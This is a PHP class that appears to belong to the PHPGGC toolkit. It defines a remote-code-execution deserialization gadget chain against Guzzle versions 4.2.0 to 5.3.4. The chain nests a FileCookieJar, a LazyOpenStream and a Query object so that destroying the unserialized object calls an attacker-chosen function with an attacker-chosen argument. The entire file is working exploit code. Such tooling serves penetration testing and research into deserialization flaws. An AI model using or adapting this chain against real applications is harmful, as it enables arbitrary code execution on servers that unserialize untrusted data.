<?php

namespace GadgetChain\Guzzle;

class RCE5 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '4.2.0 <= 5.3.4';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The function is called more than once. An exception is thrown after it has run.';

    public function generate(array $parameters)
    {
        $function = $parameters['function'];
        $parameter = $parameters['parameter'];

        $query = new \GuzzleHttp\Query($function, $parameter);
        $stream = new \GuzzleHttp\Stream\LazyOpenStream($query);

        return new \GuzzleHttp\Cookie\FileCookieJar([$stream]);
    }
}
